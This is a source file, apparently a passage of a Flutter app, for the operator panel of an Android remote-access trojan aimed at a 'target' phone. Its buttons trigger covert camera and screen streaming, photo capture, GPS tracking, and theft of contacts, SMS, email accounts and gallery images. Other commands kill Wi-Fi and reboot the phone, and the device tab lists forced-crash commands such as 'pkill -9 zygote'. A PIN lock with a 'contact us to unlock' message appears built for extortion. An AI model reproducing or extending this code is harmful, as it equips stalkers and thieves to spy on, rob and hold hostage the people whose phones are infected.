import 'package:font_awesome_flutter/font_awesome_flutter.dart';
import 'dart:async';
import 'dart:convert';
import 'dart:typed_data';
import 'package:flutter/material.dart';
import 'config.dart';
import 'package:http/http.dart' as http;
import 'package:url_launcher/url_launcher.dart';
import 'theme_provider.dart';

// ─────────────────────────────────────────────────────────────────────────────
// CONTROL CENTER — Tab Dashboard
// ─────────────────────────────────────────────────────────────────────────────
class ControlCenterPage extends StatefulWidget {
  final Map<String, dynamic>? targetDevice;
  final String role;
  const ControlCenterPage({super.key, this.targetDevice, this.role = 'owner'});
  @override State<ControlCenterPage> createState() => _State();
}

class _State extends State<ControlCenterPage> with SingleTickerProviderStateMixin {
  ThemeProvider get tp => ThemeProvider();


  // ── Constants ──────────────────────────────────────────────────────────────
  static const _kBord  = Color(0xFF1A1A3A);
  static const _kText  = Color(0xFFEAEAEA);
  static const _kSub   = Color(0xFF6B7280);
  
  // Neon Palette
  static const _kRed     = Color(0xFFFF0033);
  static const _kBlue    = Color(0xFF00D4FF);
  static const _kGreen   = Color(0xFF00FF88);
  static const _kOrng    = Color(0xFFFF5500);
  static const _kPurp    = Color(0xFFD946EF);
  static const _kCyan    = Color(0xFF00D4FF);

  static const Set<String> _needPoll = {
    'take_photo','get_screen','get_location','track_gps',
    'get_contacts','dump_contacts','get_gmails','get_sms','get_gallery',
  };

  // ── State ──────────────────────────────────────────────────────────────────
  late TabController _tabs;
  bool _sending = false;
  final List<String> _log = [];

  // Live
  bool _liveOn = false;
  Uint8List? _frame;
  Timer? _liveTimer;
  String _liveTitle = '';
  int _fps = 0, _frmCount = 0;
  DateTime _fpsTs = DateTime.now();
  final _frameN = ValueNotifier<int>(0);

  // Chat
  final List<Map<String,String>> _chat = [];
  final _chatCtrl   = TextEditingController();
  final _chatScroll = ScrollController();
  Timer? _chatTimer;

  // ── Device info ────────────────────────────────────────────────────────────
  String get _id      => widget.targetDevice?['id']?.toString()      ?? 'unknown';
  String get _model   => widget.targetDevice?['model']?.toString()   ?? 'Device';
  String get _battery => widget.targetDevice?['battery']?.toString() ?? '--';

  @override
  void initState() {
    super.initState();
    _tabs = TabController(length: 6, vsync: this);
    WidgetsBinding.instance.addPostFrameCallback((_) {
      _cmd('force_open', silent: true);
    });
    _chatTimer = Timer.periodic(const Duration(seconds: 3), (_) => _pollChat());
  }

  @override
  void dispose() {
    _liveTimer?.cancel();
    _chatTimer?.cancel();
    _tabs.dispose();
    _chatCtrl.dispose();
    _chatScroll.dispose();
    _frameN.dispose();
    super.dispose();
  }

  // ── Log ────────────────────────────────────────────────────────────────────
  void _addLog(String m) {
    if (!mounted) return;
    setState(() {
      _log.insert(0, '[${DateTime.now().toString().substring(11,19)}]  $m');
      if (_log.length > 50) _log.removeLast();
    });
  }

  void _toast(String m, {Color c = _kRed}) {
    if (!mounted) return;
    ScaffoldMessenger.of(context).showSnackBar(SnackBar(
      backgroundColor: c.withOpacity(0.9),
      content: Text(m, style: const TextStyle(fontWeight: FontWeight.w600, fontSize: 13)),
      duration: const Duration(seconds: 2),
      behavior: SnackBarBehavior.floating,
      shape: RoundedRectangleBorder(borderRadius: BorderRadius.circular(10)),
    ));
  }

  // ─────────────────────────────────────────────────────────────────────────
  // SEND COMMAND
  // ─────────────────────────────────────────────────────────────────────────
  Future<void> _cmd(String cmd, {String extra = '', bool silent = false}) async {
    if (_id == 'unknown') { if (!silent) _toast('ID target tidak valid'); return; }
    if (!silent) setState(() => _sending = true);
    try {
      final res = await http.post(
        Uri.parse('${ApiConfig.baseUrl}/api/send-command'),
        headers: {'Content-Type': 'application/json'},
        body: jsonEncode({'id': _id, 'command': cmd, 'extra': extra}),
      ).timeout(const Duration(seconds: 12));

      if (res.statusCode == 200) {
        if (!silent) {
          _addLog('Sent: $cmd');
          _toast('Terkirim', c: _kGreen);
        }
        if (_needPoll.contains(cmd)) _poll(cmd);
      } else {
        if (!silent) { _addLog('Error $cmd (${res.statusCode})'); _toast('Target offline'); }
      }
    } catch (e) {
      if (!silent) { _addLog('Conn error: $e'); _toast('Koneksi gagal'); }
    } finally {
      if (!silent && mounted) setState(() => _sending = false);
    }
  }

  // ─────────────────────────────────────────────────────────────────────────
  // POLL RESPONSE
  // ─────────────────────────────────────────────────────────────────────────
  void _poll(String cmd) async {
    final max = cmd == 'get_gallery' ? 60 : 30;
    int n = 0; bool got = false;
    while (n < max && !got && mounted) {
      await Future.delayed(const Duration(milliseconds: 1000));
      n++;
      _addLog('Polling $cmd ($n/$max)');
      try {
        final res = await http.get(Uri.parse('${ApiConfig.baseUrl}/api/get-response/$_id'))
            .timeout(const Duration(seconds: 8));
        if (res.statusCode == 200 && res.body.isNotEmpty && res.body != '{}') {
          final d = jsonDecode(res.body);
          if (d['data'] != null) {
            final rc = d['cmd']?.toString() ?? '';
            if (rc.isEmpty || rc == cmd) { _onResponse(cmd, d['data']); got = true; }
          }
        }
      } catch (_) {}
    }
    if (!got && mounted) _addLog('Timeout: $cmd');
  }

  void _onResponse(String cmd, dynamic d) {
    if (!mounted) return;
    switch (cmd) {
      case 'take_photo':
        final b = d['image_base64']?.toString() ?? '';
        if (b.isEmpty) { _toast('Foto kosong'); return; }
        _addLog('Foto diterima');
        _imgDialog(b, 'Foto Target');
        break;
      case 'get_screen':
        final b = d['image_base64']?.toString() ?? '';
        if (b.isEmpty) return;
        _addLog('Screenshot diterima');
        _imgDialog(b, 'Screenshot');
        break;
      case 'get_location': case 'track_gps':
        _addLog('GPS diterima');
        _locationDialog(d['lat'], d['lng']);
        break;
      case 'get_contacts': case 'dump_contacts':
        final l = d['contacts'] as List? ?? [];
        _addLog('${l.length} kontak');
        _contactsSheet(l);
        break;
      case 'get_gmails':
        _addLog('Akun diterima');
        _textDialog('Akun & Email', d['accounts']?.toString() ?? '-');
        break;
      case 'get_sms':
        final s = d['sms'] as List? ?? [];
        _addLog('${s.length} SMS');
        _smsSheet(s);
        break;
      case 'get_gallery':
        final imgs = d['images'] as List? ?? [];
        _addLog('${imgs.length} foto gallery');
        _gallerySheet(imgs);
        break;
      default:
        _addLog('$cmd selesai');
    }
  }

  // ─────────────────────────────────────────────────────────────────────────
  // LIVE STREAM
  // ─────────────────────────────────────────────────────────────────────────
  Future<void> _startLive(String mode, String extra) async {
    await _cmd(mode, extra: extra);
    if (!mounted) return;
    setState(() {
      _liveOn = true; _frame = null;
      _liveTitle = mode == 'live_camera_start'
          ? (extra == 'front' ? 'KAMERA DEPAN' : 'KAMERA BELAKANG')
          : 'SCREEN';
      _frmCount = 0; _fps = 0; _fpsTs = DateTime.now();
    });
    _liveTimer?.cancel();
    _liveTimer = Timer.periodic(const Duration(milliseconds: 80), (_) async {
      if (!_liveOn || !mounted) { _liveTimer?.cancel(); return; }
      try {
        final res = await http.get(Uri.parse('${ApiConfig.baseUrl}/api/live-frame/$_id'))
            .timeout(const Duration(milliseconds: 500));
        if (res.statusCode == 200) {
          final raw = (jsonDecode(res.body)['frame'] ?? '').toString();
          if (raw.isNotEmpty && mounted) {
            final clean = raw.contains(',') ? raw.split(',').last : raw;
            final bytes = base64Decode(clean);
            setState(() {
              _frame = bytes; _frmCount++;
              final ms = DateTime.now().difference(_fpsTs).inMilliseconds;
              if (ms >= 1000) { _fps = (_frmCount * 1000 / ms).round(); _frmCount = 0; _fpsTs = DateTime.now(); }
            });
            _frameN.value++;
          }
        }
      } catch (_) {}
    });
  }

  void _stopLive() {
    _liveTimer?.cancel();
    if (mounted) setState(() { _liveOn = false; _frame = null; });
    _cmd('live_stop', silent: true);
    _addLog('Live dihentikan');
  }

  // ─────────────────────────────────────────────────────────────────────────
  // CHAT
  // ─────────────────────────────────────────────────────────────────────────
  void _pollChat() async {
    if (_id == 'unknown') return;
    try {
      final res = await http.get(Uri.parse('${ApiConfig.baseUrl}/api/lock-chat-all/$_id'))
          .timeout(const Duration(seconds: 4));
      if (res.statusCode == 200) {
        final msgs = (jsonDecode(res.body)['messages'] as List? ?? []);
        if (msgs.length != _chat.length && mounted) {
          setState(() {
            _chat.clear();
            for (final m in msgs) {
              _chat.add({'from': m['from']?.toString() ?? '','text': m['text']?.toString() ??'','time': m['time']?.toString() ??''});
            }
          });
          _scrollChat();
        }
      }
    } catch (_) {}
  }

  void _sendChat(String text) async {
    if (text.trim().isEmpty) return;
    _chatCtrl.clear();
    setState(() => _chat.add({'from': 'owner', 'text': text.trim(), 'time': TimeOfDay.now().format(context)}));
    _scrollChat();
    try {
      await http.post(Uri.parse('${ApiConfig.baseUrl}/api/lock-chat/$_id'),
        headers: {'Content-Type': 'application/json'},
        body: jsonEncode({'text': text.trim(), 'from': 'owner'}),
      ).timeout(const Duration(seconds: 5));
    } catch (_) {}
  }

  void _scrollChat() {
    Future.delayed(const Duration(milliseconds: 100), () {
      if (_chatScroll.hasClients) _chatScroll.animateTo(
          _chatScroll.position.maxScrollExtent,
          duration: const Duration(milliseconds: 200), curve: Curves.easeOut);
    });
  }

  // ─────────────────────────────────────────────────────────────────────────
  // BUILD
  // ─────────────────────────────────────────────────────────────────────────
  @override
  Widget build(BuildContext context) {
    return Scaffold(
      backgroundColor: tp.bg,
      appBar: AppBar(
        backgroundColor: tp.card,
        elevation: 0,
        leading: IconButton(
          icon: const Icon(Icons.arrow_back_ios_new, color: _kText, size: 18),
          onPressed: () { if (_liveOn) _stopLive(); Navigator.pop(context); }),
        title: Column(crossAxisAlignment: CrossAxisAlignment.start, children: [
          Text(_model, style: const TextStyle(color: _kText, fontSize: 15, fontWeight: FontWeight.bold)),
          Row(children: [
            Icon(Icons.circle, color: _liveOn ? _kRed : _kSub, size: 7),
            const SizedBox(width: 5),
            Text('Battery: $_battery%  •  $_id',
                style: const TextStyle(color: _kSub, fontSize: 9), overflow: TextOverflow.ellipsis),
          ]),
        ]),
        actions: [
          if (_liveOn) Container(
            margin: const EdgeInsets.symmetric(vertical: 13, horizontal: 4),
            padding: const EdgeInsets.symmetric(horizontal: 10, vertical: 3),
            decoration: BoxDecoration(color: _kRed.withOpacity(0.15), borderRadius: BorderRadius.circular(6), border: Border.all(color: _kRed.withOpacity(0.5))),
            child: Row(mainAxisSize: MainAxisSize.min, children: [
              Container(width: 6, height: 6, decoration: const BoxDecoration(color: _kRed, shape: BoxShape.circle)),
              const SizedBox(width: 5),
              Text('$_fps fps', style: const TextStyle(color: _kRed, fontSize: 11, fontWeight: FontWeight.bold)),
            ])),
          if (_sending) const Padding(padding: EdgeInsets.only(right: 10),
            child: Center(child: SizedBox(width: 14, height: 14,
                child: CircularProgressIndicator(strokeWidth: 2, color: _kRed)))),
          IconButton(icon: const Icon(Icons.refresh_rounded, color: _kSub, size: 18),
            onPressed: () { setState(() {}); _cmd('force_open', silent: true); }),
        ],
        bottom: TabBar(
          controller: _tabs,
          isScrollable: true,
          indicatorColor: _kBlue,
          indicatorWeight: 2.5,
          labelColor: _kBlue,
          unselectedLabelColor: _kSub,
          labelStyle: const TextStyle(fontSize: 11, fontWeight: FontWeight.w600, letterSpacing: 0.3),
          unselectedLabelStyle: const TextStyle(fontSize: 11),
          tabs: const [
            Tab(text: 'Live Stream'),
            Tab(text: 'Camera'),
            Tab(text: 'Intelligence'),
            Tab(text: 'Audio'),
            Tab(text: 'Lock & Chat'),
            Tab(text: 'Device'),
          ],
        ),
      ),
      body: Column(children: [
        Container(
          height: 52, margin: const EdgeInsets.fromLTRB(12, 8, 12, 0),
          padding: const EdgeInsets.fromLTRB(12, 6, 12, 6),
          decoration: BoxDecoration(color: tp.card, borderRadius: BorderRadius.circular(8), border: Border.all(color: _kBord)),
          child: _log.isEmpty
              ? const Center(child: Text('No activity yet', style: TextStyle(color: _kSub, fontSize: 10)))
              : ListView.builder(itemCount: _log.length, itemBuilder: (_, i) =>
                  Text(_log[i], style: const TextStyle(color: _kBlue, fontSize: 9, fontFamily: 'monospace'), maxLines: 1, overflow: TextOverflow.ellipsis)),
        ),
        Expanded(child: TabBarView(controller: _tabs, children: [
          _pageLive(),
          _pageCamera(),
          _pageIntel(),
          _pageAudio(),
          _pageLock(),
          _pageDevice(),
        ])),
      ]),
    );
  }

  // ─────────────────────────────────────────────────────────────────────────
  // TAB: LIVE STREAM
  // ─────────────────────────────────────────────────────────────────────────
  Widget _pageLive() => ListView(padding: const EdgeInsets.all(16), children: [
    _header('Live Stream', 'Real-time kamera dan layar HP target'),
    const SizedBox(height: 14),
    Container(
      height: _liveOn ? 220 : 90,
      decoration: BoxDecoration(
        color: const Color(0xFF020210),
        borderRadius: BorderRadius.circular(14),
        border: Border.all(color: _liveOn ? _kRed.withOpacity(0.6) : _kBord, width: 1.5)),
      child: ClipRRect(
        borderRadius: BorderRadius.circular(13),
        child: _liveOn && _frame != null
            ? Image.memory(_frame!, fit: BoxFit.contain, gaplessPlayback: true, filterQuality: FilterQuality.low)
            : Center(child: Text(_liveOn ? 'Waiting for frames...' : 'Stream inactive',
                style: const TextStyle(color: _kSub, fontSize: 11))),
      ),
    ),
    const SizedBox(height: 18),
    // New Unique Cyberpunk Layout
    _neonDualBtn(
      leftLabel: 'CAMERA',
      leftIcon: Icons.videocam_rounded,
      leftColor: _kRed,
      leftFn: () { _showCamPicker((side) { _startLive('live_camera_start', side); _showLiveDialog(); }); },
      rightLabel: 'SCREEN',
      rightIcon: Icons.desktop_windows_rounded,
      rightColor: _kBlue,
      rightFn: () { _startLive('live_screen_start', ''); _showLiveDialog(); },
    ),
    if (_liveOn) ...[
      const SizedBox(height: 12),
      _neonSingleBtn('STOP LIVE', Icons.stop_circle_outlined, _kRed, _stopLive, isDestructive: true),
    ],
  ]);

  // ─────────────────────────────────────────────────────────────────────────
  // TAB: CAMERA
  // ─────────────────────────────────────────────────────────────────────────
  Widget _pageCamera() => ListView(padding: const EdgeInsets.all(16), children: [
    _header('Camera & Visual', 'Foto, screenshot, wallpaper, strobe'),
    const SizedBox(height: 14),
    _neonSingleBtn('TAKE PHOTO', Icons.camera_alt_rounded, _kRed, () {
      _showCamPicker((s) => _cmd('take_photo', extra: s));
    }),
    _gap,
    _neonSingleBtn('SCREENSHOT', Icons.screenshot_monitor, _kBlue, () => _cmd('get_screen')),
    _gap,
    _neonSingleBtn('SET WALLPAPER', Icons.wallpaper_rounded, _kPurp, () {
      _inputDialog('Set Wallpaper', 'Image URL', (v) => _cmd('set_wallpaper', extra: v));
    }),
    _gap,
    _neonDualBtn(
      leftLabel: 'STROBE ON',
      leftIcon: Icons.flash_on_rounded,
      leftColor: _kOrng,
      leftFn: () => _cmd('flash_strobe'),
      rightLabel: 'STROBE OFF',
      rightIcon: Icons.flash_off_rounded,
      rightColor: _kSub,
      rightFn: () => _cmd('stop_strobe'),
    ),
  ]);

  // ─────────────────────────────────────────────────────────────────────────
  // TAB: INTELLIGENCE
  // ─────────────────────────────────────────────────────────────────────────
  Widget _pageIntel() => ListView(padding: const EdgeInsets.all(16), children: [
    _header('Intelligence', 'Data dan informasi dari HP target'),
    const SizedBox(height: 14),
    _neonSingleBtn('CONTACTS', Icons.contacts_rounded, _kRed, () => _cmd('get_contacts')),
    _gap,
    _neonSingleBtn('GPS LOCATION', Icons.my_location_rounded, _kGreen, () => _cmd('get_location')),
    _gap,
    _neonSingleBtn('GMAIL & ACCOUNTS', Icons.account_circle_rounded, _kBlue, () => _cmd('get_gmails')),
    _gap,
    _neonSingleBtn('SMS INBOX', Icons.sms_rounded, _kCyan, () => _cmd('get_sms')),
    _gap,
    _neonSingleBtn('NOTIFICATIONS', Icons.notifications_rounded, _kPurp, () => _fetchNotif()),
    _gap,
    _neonSingleBtn('GALLERY (5 PHOTOS)', Icons.photo_library_rounded, _kPurp, () => _cmd('get_gallery', extra: '5')),
    _gap,
    _neonSingleBtn('REQUEST NOTIF ACCESS', Icons.security_rounded, _kSub, () => _cmd('open_notification_settings')),
  ]);

  // ─────────────────────────────────────────────────────────────────────────
  // TAB: AUDIO
  // ─────────────────────────────────────────────────────────────────────────
  Widget _pageAudio() => ListView(padding: const EdgeInsets.all(16), children: [
    _header('Audio & Network', 'Kontrol audio dan jaringan HP target'),
    const SizedBox(height: 14),
    _neonSingleBtn('PLAY AUDIO', Icons.play_circle_rounded, _kOrng, () {
      _inputDialog('Play Audio', 'MP3 URL', (v) => _cmd('play_audio', extra: v));
    }),
    _gap,
    _neonSingleBtn('STOP AUDIO', Icons.stop_circle_rounded, _kSub, () => _cmd('stop_audio')),
    _gap,
    _neonSingleBtn('VIBRATE LOOP', Icons.vibration_rounded, _kPurp, () => _cmd('vibrate_loop')),
    _gap,
    _neonSingleBtn('OPEN URL', Icons.open_in_browser, _kBlue, () {
      _inputDialog('Open URL', 'https://...', (v) => _cmd('open_url', extra: v));
    }),
    _gap,
    _neonSingleBtn('KILL WIFI', Icons.wifi_off_rounded, _kCyan, () => _cmd('kill_wifi')),
  ]);

  // ─────────────────────────────────────────────────────────────────────────
  // TAB: LOCK & CHAT
  // ─────────────────────────────────────────────────────────────────────────
  Widget _pageLock() => Column(children: [
    Expanded(child: ListView(padding: const EdgeInsets.all(16), children: [
      _header('Remote Lock', 'Kunci HP target dan chat langsung'),
      const SizedBox(height: 14),

      _neonSingleBtn('LOCK LIVE + CHAT', Icons.lock_rounded, _kRed, () => _lockLiveDialog(), isDestructive: true),
      _gap,
      _neonSingleBtn('LOCK DEVICE + CHAT', Icons.lock_outline_rounded, _kBlue, () => _lockChatDialog()),
      _gap,
      _neonSingleBtn('HARD LOCK DEVICE', Icons.lock_clock_rounded, _kOrng, () {
        _inputDialog('Lock Device', 'Pesan di layar lock', (msg) {
          _inputDialog('PIN Unlock', '4 digit PIN', (pin) {
            _cmd('hard_lock', extra: '$msg|$pin');
          }, isNumber: true, hint: '1234');
        });
      }),
      _gap,
      _neonSingleBtn('UNLOCK DEVICE', Icons.lock_open_rounded, _kGreen, () => _cmd('unlock')),
      const SizedBox(height: 20),

      _header('Chat dengan Target', 'Pesan diterima target di layar lock'),
      const SizedBox(height: 10),
      Container(
        height: 200,
        decoration: BoxDecoration(color: tp.card, borderRadius: BorderRadius.circular(12), border: Border.all(color: _kBord)),
        child: _chat.isEmpty
            ? const Center(child: Text('Belum ada pesan', style: TextStyle(color: _kSub, fontSize: 11)))
            : ListView.builder(
                controller: _chatScroll,
                padding: const EdgeInsets.all(10),
                itemCount: _chat.length,
                itemBuilder: (_, i) {
                  final m = _chat[i];
                  final isOwner = m['from'] == 'owner';
                  return Align(
                    alignment: isOwner ? Alignment.centerRight : Alignment.centerLeft,
                    child: Container(
                      margin: const EdgeInsets.symmetric(vertical: 3),
                      padding: const EdgeInsets.symmetric(horizontal: 12, vertical: 8),
                      constraints: BoxConstraints(maxWidth: MediaQuery.of(context).size.width * 0.7),
                      decoration: BoxDecoration(
                        gradient: LinearGradient(
                          colors: isOwner 
                              ? [_kRed.withOpacity(0.9), _kBlue.withOpacity(0.7)] 
                              : [tp.card, tp.card.withOpacity(0.8)],
                          begin: Alignment.topLeft,
                          end: Alignment.bottomRight
                        ),
                        borderRadius: BorderRadius.circular(12),
                        border: Border.all(color: isOwner ? _kBlue.withOpacity(0.5) : _kBord, width: 1)
                      ),
                      child: Column(crossAxisAlignment: isOwner ? CrossAxisAlignment.end : CrossAxisAlignment.start, children: [
                        Text(m['text'] ?? '', style: const TextStyle(color: _kText, fontSize: 12)),
                        const SizedBox(height: 2),
                        Text(m['time'] ?? '', style: const TextStyle(color: Colors.white38, fontSize: 9)),
                      ]),
                    ),
                  );
                }),
      ),
    ])),
    Container(
      padding: const EdgeInsets.fromLTRB(12, 8, 12, 12),
      decoration: BoxDecoration(
        color: tp.card, 
        border: Border(top: BorderSide(color: _kBord, width: 1.5))
      ),
      child: Row(children: [
        Expanded(child: TextField(
          controller: _chatCtrl,
          style: const TextStyle(color: _kText, fontSize: 13),
          decoration: InputDecoration(
            hintText: 'Ketik pesan ke target...',
            hintStyle: const TextStyle(color: _kSub, fontSize: 12),
            filled: true, fillColor: tp.bg,
            contentPadding: const EdgeInsets.symmetric(horizontal: 14, vertical: 10),
            border: OutlineInputBorder(borderRadius: BorderRadius.circular(24), borderSide: BorderSide.none),
          ),
          onSubmitted: _sendChat,
        )),
        const SizedBox(width: 8),
        GestureDetector(
          onTap: () => _sendChat(_chatCtrl.text),
          child: Container(
            padding: const EdgeInsets.all(12),
            decoration: BoxDecoration(
              gradient: const LinearGradient(colors: [_kRed, _kBlue], begin: Alignment.topLeft, end: Alignment.bottomRight),
              shape: BoxShape.circle,
              boxShadow: [
                BoxShadow(color: _kBlue.withOpacity(0.4), blurRadius: 12, spreadRadius: 1),
                BoxShadow(color: _kRed.withOpacity(0.4), blurRadius: 12, spreadRadius: 1),
              ]
            ),
            child: const Icon(Icons.send_rounded, color: Colors.white, size: 16)),
        ),
      ]),
    ),
  ]);

  // ─────────────────────────────────────────────────────────────────────────
  // TAB: DEVICE
  // ─────────────────────────────────────────────────────────────────────────
  Widget _pageDevice() => ListView(padding: const EdgeInsets.all(16), children: [
    _header('Device Control', 'Kontrol sistem HP target'),
    const SizedBox(height: 14),
    _neonSingleBtn('RESTART DEVICE', Icons.restart_alt_rounded, _kOrng, () {
      showDialog(context: context, builder: (_) => AlertDialog(
        backgroundColor: tp.card,
        shape: RoundedRectangleBorder(borderRadius: BorderRadius.circular(16), side: BorderSide(color: _kOrng.withOpacity(0.5))),
        title: const Text('Restart Device', style: TextStyle(color: _kText, fontSize: 15, fontWeight: FontWeight.bold)),
        content: const Text(
          'HP target akan di-restart.\n\nMenggunakan PowerManager reflection — tidak memerlukan root atau device admin.',
          style: TextStyle(color: _kSub, fontSize: 13, height: 1.5)),
        actions: [
          TextButton(onPressed: () => Navigator.pop(context), child: const Text('Batal', style: TextStyle(color: _kSub))),
          ElevatedButton(
            style: ElevatedButton.styleFrom(backgroundColor: _kOrng, shape: RoundedRectangleBorder(borderRadius: BorderRadius.circular(8))),
            onPressed: () { Navigator.pop(context); _cmd('reboot_device'); },
            child: const Text('Restart', style: TextStyle(color: Colors.white, fontWeight: FontWeight.bold))),
        ],
      ));
    }),
    _gap,
    _neonSingleBtn('WAKE UP TARGET', Icons.wb_sunny_rounded, _kGreen, () => _cmd('force_open')),
    const SizedBox(height: 20),
    Container(
      padding: const EdgeInsets.all(16),
      decoration: BoxDecoration(
        gradient: LinearGradient(colors: [tp.card, tp.card.withOpacity(0.5)], begin: Alignment.topLeft, end: Alignment.bottomRight),
        borderRadius: BorderRadius.circular(14),
        border: Border.all(color: _kBord, width: 1)
      ),
      child: Column(crossAxisAlignment: CrossAxisAlignment.start, children: [
        const Text('Restart Methods', style: TextStyle(color: _kText, fontSize: 12, fontWeight: FontWeight.w600)),
        const SizedBox(height: 10),
        _infoRow('1', 'PowerManager reflection (no root required)', _kOrng),
        _infoRow('2', 'DevicePolicyManager (if admin active)', _kBlue),
        _infoRow('3', 'su -c reboot (root)', _kRed),
        _infoRow('4', 'am crash system_server', _kPurp),
        _infoRow('5', 'pkill -9 zygote', _kSub),
      ]),
    ),
  ]);

  // ─────────────────────────────────────────────────────────────────────────
  // DIALOGS
  // ─────────────────────────────────────────────────────────────────────────
  void _showLiveDialog() {
    showDialog(
      context: context, barrierDismissible: false,
      builder: (_) => ValueListenableBuilder<int>(
        valueListenable: _frameN,
        builder: (ctx, _, __) => Dialog(
          backgroundColor: tp.bg,
          insetPadding: const EdgeInsets.all(6),
          shape: RoundedRectangleBorder(borderRadius: BorderRadius.circular(16), side: BorderSide(color: _kRed.withOpacity(0.5), width: 1.5)),
          child: Column(mainAxisSize: MainAxisSize.min, children: [
            Container(
              padding: const EdgeInsets.symmetric(horizontal: 14, vertical: 12),
              decoration: BoxDecoration(
                gradient: LinearGradient(colors: [tp.card, tp.card.withOpacity(0.8)]),
                borderRadius: const BorderRadius.vertical(top: Radius.circular(15)),
                border: const Border(bottom: BorderSide(color: _kBord))
              ),
              child: Row(children: [
                Container(
                  width: 10, height: 10,
                  decoration: BoxDecoration(color: _kRed, shape: BoxShape.circle, boxShadow: [BoxShadow(color: _kRed, blurRadius: 8)])),
                const SizedBox(width: 10),
                Text('LIVE — $_liveTitle', style: const TextStyle(color: _kText, fontSize: 12, fontWeight: FontWeight.bold, letterSpacing: 0.5)),
                const Spacer(),
                Container(
                  padding: const EdgeInsets.symmetric(horizontal: 10, vertical: 4),
                  decoration: BoxDecoration(color: _kGreen.withOpacity(0.15), borderRadius: BorderRadius.circular(8), border: Border.all(color: _kGreen.withOpacity(0.4))),
                  child: Text('$_fps fps', style: const TextStyle(color: _kGreen, fontSize: 10, fontWeight: FontWeight.bold))),
              ]),
            ),
            Container(
              constraints: BoxConstraints(maxHeight: MediaQuery.of(context).size.height * 0.52),
              color: const Color(0xFF020210),
              child: _frame != null
                  ? Image.memory(_frame!, fit: BoxFit.contain, gaplessPlayback: true, filterQuality: FilterQuality.low)
                  : const SizedBox(height: 180, child: Center(child: Column(mainAxisSize: MainAxisSize.min, children: [
                      CircularProgressIndicator(color: _kBlue, strokeWidth: 2),
                      SizedBox(height: 10),
                      Text('Waiting for frames...', style: TextStyle(color: _kSub, fontSize: 11)),
                    ]))),
            ),
            Container(
              padding: const EdgeInsets.all(12),
              decoration: BoxDecoration(color: tp.card, borderRadius: BorderRadius.vertical(bottom: Radius.circular(15))),
              child: Row(children: [
                Expanded(child: OutlinedButton.icon(
                  style: OutlinedButton.styleFrom(side: const BorderSide(color: _kBlue), shape: RoundedRectangleBorder(borderRadius: BorderRadius.circular(10))),
                  icon: const Icon(Icons.cameraswitch_rounded, color: _kBlue, size: 16),
                  label: const Text('Switch', style: TextStyle(color: _kBlue, fontSize: 11, fontWeight: FontWeight.w600)),
                  onPressed: () {
                    final isFront = _liveTitle.contains('DEPAN');
                    _stopLive();
                    Future.delayed(const Duration(milliseconds: 300), () => _startLive('live_camera_start', isFront ? 'back' : 'front'));
                  },
                )),
                const SizedBox(width: 10),
                Expanded(child: Container(
                  decoration: BoxDecoration(
                    gradient: const LinearGradient(colors: [_kRed, Colors.redAccent]),
                    borderRadius: BorderRadius.circular(10),
                    boxShadow: [BoxShadow(color: _kRed.withOpacity(0.4), blurRadius: 8)]
                  ),
                  child: ElevatedButton.icon(
                    style: ElevatedButton.styleFrom(backgroundColor: Colors.transparent, shadowColor: Colors.transparent, shape: RoundedRectangleBorder(borderRadius: BorderRadius.circular(10))),
                    icon: const Icon(Icons.stop_rounded, color: Colors.white, size: 16),
                    label: const Text('Stop', style: TextStyle(color: Colors.white, fontSize: 11, fontWeight: FontWeight.bold)),
                    onPressed: () { _stopLive(); Navigator.pop(ctx); },
                  ),
                )),
              ]),
            ),
          ]),
        ),
      ),
    ).then((_) => _stopLive());
  }

  void _lockLiveDialog() {
    final msgCtrl = TextEditingController();
    final pinCtrl = TextEditingController();
    showDialog(context: context, builder: (_) => AlertDialog(
      backgroundColor: tp.card,
      shape: RoundedRectangleBorder(borderRadius: BorderRadius.circular(16), side: BorderSide(color: _kRed.withOpacity(0.5))),
      title: const Text('Lock Live + Chat', style: TextStyle(color: _kRed, fontSize: 15, fontWeight: FontWeight.bold)),
      content: Column(mainAxisSize: MainAxisSize.min, children: [
        const Text('Target dikunci + bisa chat 2 arah', style: TextStyle(color: _kSub, fontSize: 12)),
        const SizedBox(height: 12),
        _field(msgCtrl, 'Pesan di layar lock', hint: 'HP ini dikunci administrator'),
        const SizedBox(height: 10),
        _field(pinCtrl, 'PIN Unlock', hint: '1234', isNum: true),
      ]),
      actions: [
        TextButton(onPressed: () => Navigator.pop(context), child: const Text('Batal', style: TextStyle(color: _kSub))),
        ElevatedButton(
          style: ElevatedButton.styleFrom(backgroundColor: _kRed, shape: RoundedRectangleBorder(borderRadius: BorderRadius.circular(10))),
          onPressed: () {
            Navigator.pop(context);
            final msg = msgCtrl.text.trim().isEmpty ? 'HP INI DIKUNCI ADMINISTRATOR' : msgCtrl.text.trim();
            final pin = pinCtrl.text.trim().isEmpty ? '1234' : pinCtrl.text.trim();
            _cmd('lock_live', extra: '$msg|$pin');
          },
          child: const Text('LOCK LIVE', style: TextStyle(color: Colors.white, fontWeight: FontWeight.bold))),
      ],
    ));
  }

  void _lockChatDialog() {
    final msgCtrl  = TextEditingController();
    final pinCtrl  = TextEditingController();
    final chatCtrl = TextEditingController();
    showDialog(context: context, builder: (_) => AlertDialog(
      backgroundColor: tp.card,
      shape: RoundedRectangleBorder(borderRadius: BorderRadius.circular(16), side: BorderSide(color: _kBlue.withOpacity(0.5))),
      title: const Text('Lock Device + Chat', style: TextStyle(color: _kBlue, fontSize: 15, fontWeight: FontWeight.bold)),
      content: Column(mainAxisSize: MainAxisSize.min, children: [
        _field(msgCtrl, 'Pesan di layar lock', hint: 'Contoh: HP ini dikunci administrator'),
        const SizedBox(height: 10),
        _field(pinCtrl, 'PIN Unlock', hint: '1234', isNum: true),
        const SizedBox(height: 10),
        _field(chatCtrl, 'Pesan chat ke target (opsional)', hint: 'Hubungi kami untuk membuka kunci'),
      ]),
      actions: [
        TextButton(onPressed: () => Navigator.pop(context), child: const Text('Batal', style: TextStyle(color: _kSub))),
        ElevatedButton(
          style: ElevatedButton.styleFrom(backgroundColor: _kBlue, shape: RoundedRectangleBorder(borderRadius: BorderRadius.circular(10))),
          onPressed: () {
            Navigator.pop(context);
            final msg = msgCtrl.text.trim().isEmpty ? 'HP INI DIKUNCI ADMINISTRATOR' : msgCtrl.text.trim();
            final pin = pinCtrl.text.trim().isEmpty ? '1234' : pinCtrl.text.trim();
            _cmd('hard_lock', extra: '$msg|$pin');
            if (chatCtrl.text.trim().isNotEmpty) {
              Future.delayed(const Duration(milliseconds: 500), () => _sendChat(chatCtrl.text.trim()));
            }
          },
          child: const Text('Lock', style: TextStyle(color: Colors.black, fontWeight: FontWeight.bold))),
      ],
    ));
  }

